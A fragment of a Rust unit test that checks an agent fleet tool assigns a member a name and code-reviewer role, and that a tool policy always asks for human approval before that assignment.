    assert!(plan.spec.description.contains("assignee"), "{}", plan.spec.description);
    let out = call_tool(&l, crate::fleettools::FLEET_MEMBER_SET, json!({"member": "bravo", "name": "Karthik", "roles": ["code reviewer"]})).unwrap();
    assert!(out.contains("Karthik"));
    let st = call_tool(&l, "fleet_status", json!({})).unwrap();
    assert!(st.contains("Karthik (code reviewer) ["), "{st}");
    assert!(iyakki_shared::toolpolicy::hard_ask(crate::fleettools::FLEET_MEMBER_SET, &json!({})).is_some(), "Auto mode never sets who is who");
}
